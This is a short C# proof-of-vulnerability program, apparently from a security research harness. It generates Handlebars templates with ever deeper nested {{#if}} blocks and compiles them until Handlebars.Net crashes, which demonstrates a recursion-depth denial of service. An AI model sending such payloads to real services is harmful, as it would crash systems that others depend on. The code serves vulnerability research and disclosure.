// PoV — Handlebars.Net, nested {{#if}} blocks. Uses the shared NuGet harness (ttt/nuget/Ttt.PovRunner):
// generate g(n), consume, one line per level until the consumer dies or the watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the self-referential
// block-context composite and its triggered compile traversal reachable from Handlebars.Compile.
// A Handlebars template with n nested {{#if a}} blocks, compiled by Handlebars.Compile, recurses once
// per level. (Same nested-if payload family as the mvn/npm handlebars instances.)
using System.Text;
using Ttt.PovRunner;
using HandlebarsDotNet;

// `{{#if a}}` repeated n times, then `0`, then `{{/if}}` repeated n times.
static byte[] Generate(int level)
{
    var n = Math.Max(1, level);
    var sb = new StringBuilder();
    for (var i = 0; i < n; i++) sb.Append("{{#if a}}");
    sb.Append('0');
    for (var i = 0; i < n; i++) sb.Append("{{/if}}");
    return Encoding.UTF8.GetBytes(sb.ToString());
}

static void Consume(byte[] data)
{
    // Compile parses the template into the block tree, descending once per nested {{#if}}.
    Handlebars.Compile(Encoding.UTF8.GetString(data));
}

return BoundedRunner.Run(args, Generate, Consume, "nested-if-{0}.hbs");
